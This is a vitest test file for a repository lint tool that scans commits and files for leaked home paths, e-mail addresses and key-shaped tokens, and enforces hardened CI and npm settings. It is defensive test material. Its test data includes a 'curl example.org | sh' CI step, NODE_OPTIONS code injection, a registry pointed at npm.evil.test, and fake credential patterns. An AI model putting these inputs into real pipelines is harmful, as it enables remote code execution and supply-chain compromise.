// Self-check of npm run lint:repo (plan, section 12.6): each kind of violation is made in a
// throwaway repository, and the check must fail with the message code and the file name.
import { createHash } from 'node:crypto';
import { chmodSync, readFileSync, symlinkSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { FORBIDDEN, findEmail, findSensitive } from './repo/rules.mjs';
import { NOREPLY_EMAIL, PROJECT, TempRepo } from './testing/temp-repo';

const TOOL = 'tools/check-repo.mjs';
const SHA = 'a'.repeat(40);
/** Built from parts so that this file itself holds no such string. */
const HOME_PATH = ['', 'home', 'someone', 'project'].join('/');
const GITHUB_TOKEN = ['ghp', 'A'.repeat(36)].join('_');
const ADDRESS = ['someone', 'mail.test'].join('@');
const REGISTRY = 'https://registry.npmjs.org/';

const VALID_WORKFLOW = `name: CI
on:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  check:
    runs-on: ubuntu-24.04
    timeout-minutes: 30
    env:
      CHECK_BASE: \${{ github.event.before }}
    steps:
      - uses: actions/checkout@${SHA} # v6.0.0
        with:
          fetch-depth: 0
          persist-credentials: false
      - uses: actions/setup-node@${SHA} # v6.0.0
        with:
          node-version-file: .nvmrc
      - run: npm ci
      - run: npm run setup
      - run: npm run check
      - uses: actions/upload-artifact@${SHA} # v5.0.0
        if: failure()
        with:
          path: test-results/
          retention-days: 7
`;

let repos: TempRepo[] = [];
/** A repository with the project's .gitignore and .npmrc, a valid CI file and one clean commit. */
function repo(): TempRepo {
  const made = new TempRepo();
  repos.push(made);
  made.write('.gitignore', readFileSync(join(PROJECT, '.gitignore')));
  made.write('.npmrc', readFileSync(join(PROJECT, '.npmrc')));
  made.write('.github/workflows/ci.yml', VALID_WORKFLOW);
  made.write('docs/media.json', '{ "files": [] }\n');
  made.commit('base');
  return made;
}
afterEach(() => {
  for (const made of repos) made.cleanup();
  repos = [];
});

function expectFailure(
  result: { status: number | null; output: string },
  code: string,
  place: string,
) {
  expect(result.status, result.output).not.toBe(0);
  expect(result.output).toContain(code);
  expect(result.output).toContain(place);
}

describe('the public repository', () => {
  it('passes a clean repository with a valid CI file', () => {
    const made = repo();
    const result = made.run([TOOL]);
    expect(result.status, result.output).toBe(0);
  });

  it('keeps every line of the forbidden list in the project .gitignore', () => {
    const lines = readFileSync(join(PROJECT, '.gitignore'), 'utf8').split('\n');
    expect(FORBIDDEN.filter((entry) => !lines.includes(entry))).toEqual([]);
  });

  it('fails when a line of the forbidden list is missing from .gitignore', () => {
    const made = repo();
    made.write('.gitignore', 'node_modules/\n');
    expectFailure(made.run([TOOL]), 'REPO010', 'ref-photo/');
  });

  it.each([
    'PLAN.md',
    'docs/PLAN.md',
    'ref-photo/x.txt',
    'research/raw/scan.txt',
    '.env.local',
    '.env.d/key.json',
    'shots/a.txt',
  ])('fails a tracked forbidden path: %s', (path) => {
    const made = repo();
    made.write(path, 'x\n').commit('forbidden', {}, [path]);
    expectFailure(made.run([TOOL]), 'REPO001', path);
  });

  it('fails a forbidden file added and removed in an earlier commit', () => {
    const made = repo();
    const added = made.write('PLAN.md', 'x\n').commit('add', {}, ['PLAN.md']);
    made.git('rm', '-q', '--cached', 'PLAN.md');
    made.commit('remove');
    expectFailure(made.run([TOOL]), 'REPO001', added.slice(0, 12));
  });
});

describe('what files and commits contain', () => {
  it('fails a home directory path in a file and in a commit message', () => {
    const made = repo();
    made.write('docs/a.md', `See ${HOME_PATH}/x\n`).commit('path in file');
    expectFailure(made.run([TOOL]), 'REPO002', 'docs/a.md');
    const other = repo();
    const commit = other.write('docs/b.md', 'x\n').commit(`from ${HOME_PATH}`);
    expectFailure(other.run([TOOL]), 'REPO002', commit.slice(0, 12));
  });

  it('fails a Windows home path with doubled backslashes', () => {
    const made = repo();
    made.write('docs/a.md', ['C:', 'Users', 'someone', 'x'].join('\\\\') + '\n').commit('win');
    expectFailure(made.run([TOOL]), 'REPO002', 'docs/a.md');
  });

  it('fails a bare home directory at the end of a line, but not a URL path', () => {
    const made = repo();
    made.write('docs/a.md', `cd ${HOME_PATH.split('/').slice(0, 3).join('/')}\n`).commit('bare');
    expectFailure(made.run([TOOL]), 'REPO002', 'docs/a.md');
    const other = repo();
    other.write('docs/b.md', 'https://example.org/home/page\n').commit('url');
    expect(other.run([TOOL]).status).toBe(0);
  });

  it.each([
    ['C:', 'Users', 'someone'].join('\\'),
    ['C:', 'Users', 'someone', 'x'].join('/'),
    ['', 'home', 'Иван', 'file'].join('/'),
    `file://${['', 'Users', 'someone'].join('/')}`,
  ])('finds the home path %s', (path) => {
    expect(findSensitive(`see ${path}\n`).map((found) => found.code)).toEqual(['REPO002']);
  });

  it('fails a home path with a Cyrillic account name in a UTF-8 file and a commit', () => {
    const path = ['', 'home', 'Иван', 'x'].join('/');
    const made = repo();
    const commit = made.write('docs/a.md', `См. ${path}\n`).commit('cyrillic');
    expectFailure(made.run([TOOL]), 'REPO002', 'docs/a.md');
    expectFailure(made.run([TOOL]), 'REPO002', commit.slice(0, 12));
  });
});

describe('relative paths that hold home or Users', () => {
  it.each([
    "import { Hero } from '../ui/home/Hero/index';",
    'src/home/page/index.ts',
    './Users/list/a.json',
    'see (docs/home/notes/a.md)',
  ])('lets a relative path through: %s', (text) => {
    expect(findSensitive(`${text}\n`)).toEqual([]);
  });

  it('still finds a home path next to a relative one, and an absolute one under /mnt', () => {
    const home = ['', 'home', 'someone', 'x'].join('/');
    for (const text of [`src/home/a ${home}`, `/mnt/c${home.replace('/home', '/Users')}`])
      expect(
        findSensitive(`${text}\n`).map((found) => found.code),
        text,
      ).toEqual(['REPO002']);
  });

  it('treats a relative path longer than the walk as absolute, in linear time', () => {
    const started = Date.now();
    const found = findSensitive(`src${['', 'home', 'a'].join('/').repeat(150_000)}\n`).map(
      (item) => item.code,
    );
    expect(found).toEqual(['REPO002']);
    // gstack-timing-ok: each match walks back at most 256 characters, the bound is a wide margin
    expect(Date.now() - started).toBeLessThan(2_000);
  });
});

describe('home paths in web addresses, and key shapes', () => {
  it('lets a bare /Users/ directory in a URL through', () => {
    expect(findSensitive('https://example.org/Users/list\n')).toEqual([]);
  });

  it.each([
    'https://example.org/home/page/details',
    'см. <http://example.org/docs/Users/list/a>',
    'https://example.org/a/home/page/',
  ])('lets a home-like path of a web address through: %s', (text) => {
    expect(findSensitive(`${text}\n`)).toEqual([]);
  });

  it('scans a long line of web-address paths in linear time', () => {
    const started = Date.now();
    expect(findSensitive(`https://h${'/home/'.repeat(150_000)}\n`)).toEqual([]);
    // gstack-timing-ok: a quadratic scan of this line takes about a minute, the bound is a wide margin
    expect(Date.now() - started).toBeLessThan(2_000);
  });

  it('still finds a home path after file:/// and next to a web address', () => {
    const home = ['', 'home', 'someone', 'x'].join('/');
    expect(findSensitive(`file://${home}\n`).map((found) => found.code)).toEqual(['REPO002']);
    const both = `https://example.org/ ${home}\n`;
    expect(findSensitive(both).map((found) => found.code)).toEqual(['REPO002']);
    for (const address of [
      `sftp://me@host${home}`,
      `file://C:${home.replace('/home', '/Users')}`,
      `{"href":"https://example.org/asset","source":"${home}"}`,
      `[a](https://example.org/x)${home}`,
      `<a href="http://example.org/x">${home}</a>`,
      `url(https://example.org/x),url(${home})`,
    ])
      expect(
        findSensitive(`${address}\n`).map((found) => found.code),
        address,
      ).toEqual(['REPO002']);
  });

  it.each([
    ['GitHub', GITHUB_TOKEN],
    ['Anthropic', ['sk', 'ant', 'api03', 'A'.repeat(24)].join('-')],
    ['Google', ['AI', 'za', 'B'.repeat(35)].join('')],
    ['npm', ['npm', 'C'.repeat(36)].join('_')],
    ['Telegram', ['123456789', 'AA' + 'D'.repeat(33)].join(':')],
    ['PEM', ['-----BEGIN', 'RSA', 'PRIVATE', 'KEY-----'].join(' ')],
    ['GitHub fine-grained', ['github', 'pat', 'E'.repeat(22)].join('_')],
    ['AWS', ['AKIA', 'F'.repeat(16)].join('')],
    ['Slack', ['xoxb', 'G'.repeat(10)].join('-')],
  ])('fails a string shaped like a %s key', (_kind, key) => {
    const made = repo();
    made.write('src/a.ts', `export const t = '${key}';\n`).commit('key');
    expectFailure(made.run([TOOL]), 'REPO003', 'src/a.ts');
  });
});

describe('e-mail addresses', () => {
  it('fails a personal e-mail address in a file and in a commit message', () => {
    const address = ['someone', 'mail.test'].join('@');
    const made = repo();
    made.write('docs/a.md', `Пишите: ${address}\n`).commit('address in file');
    expectFailure(made.run([TOOL]), 'REPO014', 'docs/a.md');
    const other = repo();
    const commit = other.write('docs/b.md', 'x\n').commit(`from ${address}`);
    expectFailure(other.run([TOOL]), 'REPO014', commit.slice(0, 12));
  });

  it('finds an address under an internationalised domain', () => {
    expect(findEmail(`write to ${['someone', 'xn--80a.xn--p1ai'].join('@')}`)).not.toBeNull();
  });

  it.each([
    ['a Cyrillic mailbox', ['иван', 'почта.рф'].join('@')],
    ['a quoted local part', ['"first last"', 'mail.test'].join('@')],
  ])('finds %s', (_label, address) => {
    expect(findEmail(`write to ${address} please`)).toBe(address);
  });

  it.each(['three@0.187.0.tgz', 'pkg@1.2.3.json', 'vite@6.0.0.js'])(
    'lets a package name with its version through: %s',
    (text) => {
      expect(findEmail(`npm pack gives ${text}`)).toBeNull();
    },
  );

  it('still finds an address under a top-level domain that looks like a file ending', () => {
    for (const address of [['someone', 'mail.md'].join('@'), ['someone', 'mail.sh'].join('@')])
      expect(findEmail(`write to ${address}`)).toBe(address);
  });

  it('scans a long text full of @ in linear time', () => {
    const started = Date.now();
    expect(findEmail('a@'.repeat(500_000) + 'x'.repeat(1_000_000))).toBeNull();
    // gstack-timing-ok: a quadratic scan of this text takes minutes, the bound is a hundredfold margin
    expect(Date.now() - started).toBeLessThan(5_000);
  });

  it('lets the allowed addresses through', () => {
    const made = repo();
    const text = [
      ['1+someone', 'users.noreply.github.com'],
      ['noreply', 'anthropic.com'],
      ['someone', 'example.org'],
      ['git', 'github.com'],
    ]
      .map((parts) => parts.join('@'))
      .join('\n');
    made
      .write('docs/a.md', `${text}\nvite@8.4.0\n`)
      .commit(`Co-Authored-By: X <${['noreply', 'anthropic.com'].join('@')}>`);
    const result = made.run([TOOL]);
    expect(result.status, result.output).toBe(0);
  });
});

describe('what the scan reads', () => {
  it('scans an SVG and a file with zero bytes for home paths', () => {
    const made = repo();
    const svg = `<svg xmlns="http://www.w3.org/2000/svg"><!-- ${HOME_PATH}/a.svg --></svg>\n`;
    made.write('src/ui/a.svg', svg).commit('svg');
    expectFailure(made.run([TOOL]), 'REPO002', 'src/ui/a.svg');
    const other = repo();
    other.write('docs/a.bin.md', Buffer.concat([Buffer.from([0]), Buffer.from(`${HOME_PATH}/`)]));
    other.commit('zero byte');
    expectFailure(other.run([TOOL]), 'REPO002', 'docs/a.bin.md');
  });

  it('reads the original objects, not a replacement that hides them', () => {
    const made = repo();
    const bad = made.write('docs/a.md', `See ${HOME_PATH}/x\n`).commit('path in file');
    made.write('docs/a.md', 'clean\n').commit('clean');
    const badBlob = made.git('rev-parse', `${bad}:docs/a.md`).trim();
    const cleanBlob = made.git('rev-parse', 'HEAD:docs/a.md').trim();
    made.git('replace', badBlob, cleanBlob);
    expectFailure(made.run([TOOL]), 'REPO002', bad.slice(0, 12));
  });

  it('fails a file larger than 1 MB', () => {
    const made = repo();
    made.write('docs/big.md', 'x'.repeat(1024 * 1024 + 1)).commit('big');
    expectFailure(made.run([TOOL]), 'REPO004', 'docs/big.md');
  });

  it('fails an image without a record in docs/media.json and one with a wrong sum', () => {
    const made = repo();
    const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0, 1, 2, 3]);
    made.write('src/ui/a.png', png).commit('image');
    expectFailure(made.run([TOOL]), 'REPO005', 'src/ui/a.png');
    const entry = { path: 'src/ui/a.png', origin: 'создано в проекте', sha256: 'b'.repeat(64) };
    made.write('docs/media.json', JSON.stringify({ files: [entry] })).commit('wrong sum');
    expectFailure(made.run([TOOL]), 'REPO005', 'не совпадает');
    const sum = createHash('sha256').update(png).digest('hex');
    made.write('docs/media.json', JSON.stringify({ files: [{ ...entry, sha256: sum }] }));
    made.commit('right sum');
    expect(made.run([TOOL], { CHECK_BASE: made.git('rev-parse', 'HEAD~1').trim() }).status).toBe(0);
  });
});

describe('commit addresses and settings', () => {
  it.each([
    ['author', { GIT_AUTHOR_EMAIL: 'someone@example.org' }],
    ['committer', { GIT_COMMITTER_EMAIL: 'someone@example.org' }],
  ])('fails a commit whose %s address is not from users.noreply.github.com', (_role, env) => {
    const made = repo();
    const commit = made.write('docs/a.md', 'x\n').commit('address', env);
    expectFailure(made.run([TOOL]), 'REPO006', commit.slice(0, 12));
  });

  it.each([
    ['without ignore-scripts=true', 'engine-strict=true\n'],
    ['with a later line that turns it off', 'ignore-scripts=true\nignore-scripts = false\n'],
    ['with a quoted key that turns it off', 'ignore-scripts=true\n"ignore-scripts"=false\n'],
    ['with another spelling of the key', 'ignore-scripts=true\nIGNORE_SCRIPTS=false\n'],
    ['with a quoted value other than true', 'ignore-scripts="false"\n'],
  ])('fails .npmrc %s', (_label, text) => {
    const made = repo();
    made.write('.npmrc', text).commit('npmrc');
    expectFailure(made.run([TOOL]), 'REPO007', '.npmrc');
  });

  it('fails a lock file entry that is not an object with REPO016, not an internal error', () => {
    const made = repo();
    made.write(
      'package-lock.json',
      JSON.stringify({ lockfileVersion: 3, packages: { 'node_modules/a': null } }),
    );
    made.commit('lock');
    const result = made.run([TOOL]);
    expectFailure(result, 'REPO016', 'node_modules/a');
    expect(result.output).not.toContain('INTERNAL');
  });

  it('fails a second lock file and a lock file in the old format', () => {
    const shrink = repo();
    shrink.write('npm-shrinkwrap.json', '{"lockfileVersion":3,"packages":{}}\n').commit('shrink');
    expectFailure(shrink.run([TOOL]), 'REPO016', 'npm-shrinkwrap.json');
    const legacy = repo();
    const old = { lockfileVersion: 1, dependencies: { x: { resolved: 'git+ssh://host/x.git' } } };
    legacy.write('package-lock.json', JSON.stringify(old)).commit('old lock');
    expectFailure(legacy.run([TOOL]), 'REPO016', 'package-lock.json');
  });

  it('checks the name a link points to, not the bytes behind it', () => {
    const made = repo();
    symlinkSync(HOME_PATH, join(made.dir, 'docs-link'));
    const commit = made.commit('link', {}, ['docs-link']);
    // the working tree alone: the commit scan reads the link's blob anyway
    expectFailure(made.run([TOOL], { CHECK_BASE: commit }), 'REPO002', 'docs-link');
  });
});

describe('commit headers, lists and revisions', () => {
  it('fails an address in the commit headers, such as the tagger of a merged tag', () => {
    const made = repo();
    const tree = made.git('rev-parse', 'HEAD^{tree}').trim();
    const parent = made.git('rev-parse', 'HEAD').trim();
    const who = `Tester <${NOREPLY_EMAIL}> 1700000000 +0000`;
    const raw = [
      `tree ${tree}`,
      `parent ${parent}`,
      `author ${who}`,
      `committer ${who}`,
      `mergetag object ${parent}`,
      ' type commit',
      ' tag v1',
      ` tagger Tagger <${ADDRESS}> 1700000000 +0000`,
      ' ',
      ' signed tag',
      '',
      'merge',
      '',
    ].join('\n');
    const file = join(made.dir, '.git', 'raw-commit');
    writeFileSync(file, raw);
    const commit = made.git('hash-object', '-t', 'commit', '-w', file).trim();
    made.git('reset', '-q', '--hard', commit);
    expectFailure(made.run([TOOL]), 'REPO014', commit.slice(0, 12));
  });

  it.each([
    ['files not an array', '{"files": {}}'],
    ['null', 'null'],
    ['a null entry', '{"files": [null]}'],
    [
      'an origin outside the list',
      '{"files": [{"path": "a.png", "origin": "интернет", "sha256": "x"}]}',
    ],
    [
      'a font without a licence',
      '{"files": [{"path": "a.woff2", "origin": "шрифт", "sha256": "x"}]}',
    ],
  ])('fails a media list not in its form (REPO011): %s', (_label, text) => {
    const made = repo();
    made.write('docs/media.json', `${text}\n`).commit('media');
    const result = made.run([TOOL]);
    expectFailure(result, 'REPO011', 'docs/media.json');
    expect(result.output).not.toContain('INTERNAL');
  });

  it('fails a CHECK_BASE not in the store (REPO012)', () => {
    const other = repo();
    expectFailure(other.run([TOOL], { CHECK_BASE: 'b'.repeat(40) }), 'REPO012', 'CHECK_BASE');
  });

  it('fails a YAML file outside .github/workflows/', () => {
    const made = repo();
    made.write('config.yml', 'a: 1\n').commit('yaml');
    expectFailure(made.run([TOOL]), 'REPO009', 'config.yml');
  });
});

/** Changes of the valid CI file, each of which the rules must refuse. */
const CI_CASES: [string, (text: string) => string][] = [
  [
    'an action not pinned by a hash',
    (t) => t.replace(`actions/checkout@${SHA}`, 'actions/checkout@v6'),
  ],
  [
    'an action outside the actions organisation',
    // the valid file has no cache step: setup-node stands for every action outside the list
    (t) => t.replace(`actions/setup-node@`, 'someone/setup-node@'),
  ],
  ['an extra event', (t) => t.replace('on:\n', 'on:\n  pull_request:\n')],
  ['wider permissions', (t) => t.replace('contents: read', 'contents: write')],
  [
    'job permissions',
    (t) => t.replace('    timeout-minutes: 30\n', '    timeout-minutes: 30\n    permissions: {}\n'),
  ],
  [
    'checkout keeping credentials',
    (t) => t.replace('persist-credentials: false', 'persist-credentials: true'),
  ],
  [
    'a step that is not an npm command',
    (t) => t.replace('run: npm ci', 'run: curl example.org | sh'),
  ],
  ['an extra expression', (t) => t.replace('retention-days: 7', 'retention-days: ${{ 7 }}')],
  [
    'a reference to secrets',
    (t) =>
      t.replace('retention-days: 7', 'retention-days: 7\n          token: ${{ secrets.TOKEN }}'),
  ],
  ['another runner image', (t) => t.replace('ubuntu-24.04', 'ubuntu-latest')],
  ['no npm run check step', (t) => t.replace('      - run: npm run check\n', '')],
  [
    'the check step under the failure condition',
    (t) =>
      t
        .replace('        if: failure()\n', '')
        .replace(
          '      - run: npm run check\n',
          '      - run: npm run check\n        if: failure()\n',
        ),
  ],
  [
    'a check step that may fail',
    (t) =>
      t.replace(
        '      - run: npm run check\n',
        '      - run: npm run check\n        continue-on-error: true\n',
      ),
  ],
  [
    'a job that may fail',
    (t) =>
      t.replace(
        '    timeout-minutes: 30\n',
        '    timeout-minutes: 30\n    continue-on-error: true\n',
      ),
  ],
  ['npm exec in a step', (t) => t.replace('run: npm run setup', 'run: npm exec some-package')],
  [
    'a step with its own environment',
    (t) =>
      t.replace(
        '      - run: npm run setup\n',
        '      - run: npm run setup\n        env:\n          NODE_OPTIONS: --require ./x.js\n',
      ),
  ],
  [
    'workflow-level env',
    (t) => t.replace('permissions:\n', 'env:\n  NODE_OPTIONS: --require ./x.js\npermissions:\n'),
  ],
  [
    'workflow-level defaults',
    (t) => t.replace('permissions:\n', 'defaults:\n  run:\n    shell: bash\npermissions:\n'),
  ],
  [
    'a paths filter on push',
    (t) => t.replace('    branches: [main]\n', '    branches: [main]\n    paths-ignore: ["**"]\n'),
  ],
  [
    'another CHECK_BASE',
    (t) => t.replace('CHECK_BASE: ${{ github.event.before }}', 'CHECK_BASE: HEAD'),
  ],
  [
    'no CHECK_BASE',
    (t) => t.replace('    env:\n      CHECK_BASE: ${{ github.event.before }}\n', ''),
  ],
  [
    'checkout of another ref',
    (t) =>
      t.replace('          fetch-depth: 0\n', '          fetch-depth: 0\n          ref: old\n'),
  ],
  ['a shallow checkout', (t) => t.replace('fetch-depth: 0', 'fetch-depth: 1')],
  ['a checkout without fetch-depth', (t) => t.replace('          fetch-depth: 0\n', '')],
  ['an artifact without retention-days', (t) => t.replace('          retention-days: 7\n', '')],
  ['an artifact kept zero days', (t) => t.replace('retention-days: 7', 'retention-days: 0')],
  [
    'an expression written with a YAML escape',
    (t) =>
      t.replace(
        'path: test-results/',
        'path: test-results/\n          name: "\\x24{{ github.run_id }}"',
      ),
  ],
  ['no jobs at all', (t) => `${t.slice(0, t.indexOf('jobs:'))}jobs: {}\n`],
  [
    'a step with both uses and run',
    (t) =>
      t.replace(
        '      - run: npm run check\n',
        `      - run: npm run check\n        uses: actions/setup-node@${SHA} # v6.0.0\n`,
      ),
  ],
  ['a job without timeout-minutes', (t) => t.replace('    timeout-minutes: 30\n', '')],
  [
    'an action without its version comment',
    (t) =>
      t.replace(' # v6.0.0\n        with:\n          fetch', '\n        with:\n          fetch'),
  ],
  [
    'an unknown action input',
    (t) =>
      t.replace(
        'node-version-file: .nvmrc',
        'node-version-file: .nvmrc\n          always-auth: true',
      ),
  ],
  ['an artifact of another path', (t) => t.replace('path: test-results/', 'path: .')],
  ['npm run fix before the check', (t) => t.replace('run: npm run setup', 'run: npm run fix')],
  [
    'the setup after the check',
    (t) =>
      t.replace(
        '      - run: npm run setup\n      - run: npm run check\n',
        '      - run: npm run check\n      - run: npm run setup\n',
      ),
  ],
  [
    'a second install',
    (t) => t.replace('      - run: npm ci\n', '      - run: npm ci\n      - run: npm ci\n'),
  ],
];

describe('the CI file rules', () => {
  it.each(CI_CASES)('fails %s', (_label, mutate) => {
    const made = repo();
    const text = mutate(VALID_WORKFLOW);
    expect(text).not.toBe(VALID_WORKFLOW);
    made.write('.github/workflows/ci.yml', text).commit('ci');
    expectFailure(made.run([TOOL]), 'REPO008', '.github/workflows/ci.yml');
  });
});

describe('what keeps the gates running', () => {
  it.each([
    ['removed', (made: TempRepo) => made.remove('.github/workflows/ci.yml')],
    [
      'renamed',
      (made: TempRepo) =>
        made.remove('.github/workflows/ci.yml').write('.github/workflows/ci.yaml', VALID_WORKFLOW),
    ],
  ])('fails a CI file that is %s (REPO020)', (_label, change) => {
    const made = repo();
    change(made).commit('no ci');
    expectFailure(made.run([TOOL]), 'REPO020', '.github/workflows/ci.yml');
  });

  it.each([['fix [skip ci]'], ['fix [CI Skip]'], ['fix\n\nskip-checks: true']])(
    'fails a message that cancels the CI run: %j',
    (message) => {
      const made = repo();
      const commit = made.write('docs/a.md', 'x\n').commit(message);
      expectFailure(made.run([TOOL]), 'REPO018', commit.slice(0, 12));
    },
  );

  it('lets a message that only names the marker in words through', () => {
    const made = repo();
    made.write('docs/a.md', 'x\n').commit('explain why skip ci markers are refused');
    const result = made.run([TOOL]);
    expect(result.status, result.output).toBe(0);
  });

  it('fails a hook or a sandbox script without the executable bit', () => {
    const made = repo();
    made.write('.githooks/pre-push', '#!/bin/sh\n').write('tools/sandbox.sh', '#!/bin/sh\n');
    chmodSync(join(made.dir, '.githooks', 'pre-push'), 0o755);
    made.git('add', '--chmod=+x', '.githooks/pre-push');
    made.commit('scripts');
    const result = made.run([TOOL]);
    expectFailure(result, 'REPO019', 'tools/sandbox.sh');
    expect(result.output).not.toContain('REPO019 .githooks/pre-push');
    chmodSync(join(made.dir, 'tools', 'sandbox.sh'), 0o755);
    made.git('add', '--chmod=+x', 'tools/sandbox.sh');
    made.commit('executable');
    expect(made.run([TOOL]).status).toBe(0);
    chmodSync(join(made.dir, '.githooks', 'pre-push'), 0o644);
    expectFailure(made.run([TOOL]), 'REPO019', '.githooks/pre-push');
  });
});

describe('names and encodings', () => {
  it('fails an address in a file name and in the name of the author', () => {
    const named = repo();
    named.write(`docs/notes-${ADDRESS}.md`, '# notes\n').commit('notes');
    expectFailure(named.run([TOOL]), 'REPO014', `notes-${ADDRESS}`);
    const author = repo();
    author.write('docs/a.md', '# a\n').commit('a', { GIT_AUTHOR_NAME: ADDRESS });
    expectFailure(author.run([TOOL]), 'REPO014', 'имя автора');
  });

  it('fails a file name that is not UTF-8, in the tree and in a commit', () => {
    const made = repo();
    const name = Buffer.concat([Buffer.from(join(made.dir, 'docs', 'x')), Buffer.from([0xff])]);
    made.write('docs/keep.md', '# keep\n');
    writeFileSync(name, 'text\n');
    const commit = made.commit('bad name');
    const result = made.run([TOOL]);
    expectFailure(result, 'REPO015', commit.slice(0, 12));
  });

  it.each([HOME_PATH, ['', 'home', 'пример', 'notes'].join('/')])(
    'fails a home path in UTF-16 text of either byte order: %s',
    (path) => {
      const little = Buffer.concat([
        Buffer.from([0xff, 0xfe]),
        Buffer.from(`${path}/a`, 'utf16le'),
      ]);
      const big = Buffer.from(little).swap16();
      for (const content of [little, big, Buffer.concat([big, Buffer.from([0x0a])])]) {
        const made = repo();
        made.write('docs/utf16.md', content).commit('utf16');
        expectFailure(made.run([TOOL]), 'REPO002', 'docs/utf16.md');
      }
    },
  );
});

describe('the npm files', () => {
  const lock = (packages: object) =>
    JSON.stringify({ lockfileVersion: 3, packages: { '': {}, ...packages } });
  const good = { resolved: `${REGISTRY}a/-/a-1.0.0.tgz`, integrity: 'sha512-AAAA' };

  it('fails ignore-scripts inside a section and a changed registry', () => {
    const section = repo().write('.npmrc', '[scope]\nignore-scripts=true\n');
    expectFailure(section.run([TOOL]), 'REPO007', '.npmrc');
    const registry = repo().write(
      '.npmrc',
      'ignore-scripts=true\nregistry=https://npm.evil.test/\n',
    );
    expectFailure(registry.run([TOOL]), 'REPO016', '.npmrc');
  });

  it('passes a lock file from the registry and fails other sources and missing sums', () => {
    const made = repo().write('package-lock.json', lock({ 'node_modules/a': good }));
    expect(made.run([TOOL]).status).toBe(0);
    const cases = [
      { ...good, resolved: 'git+https://github.com/x/a.git#abc' },
      { ...good, resolved: 'file:../a' },
      { resolved: good.resolved },
      { link: true, resolved: 'a' },
    ];
    for (const entry of cases) {
      made.write('package-lock.json', lock({ 'node_modules/a': entry }));
      expectFailure(made.run([TOOL]), 'REPO016', 'node_modules/a');
    }
  });

  it('fails a .prettierignore line beyond the lock file', () => {
    const made = repo().write('.prettierignore', 'package-lock.json\nsrc/\n');
    expectFailure(made.run([TOOL]), 'REPO017', '.prettierignore');
  });
});
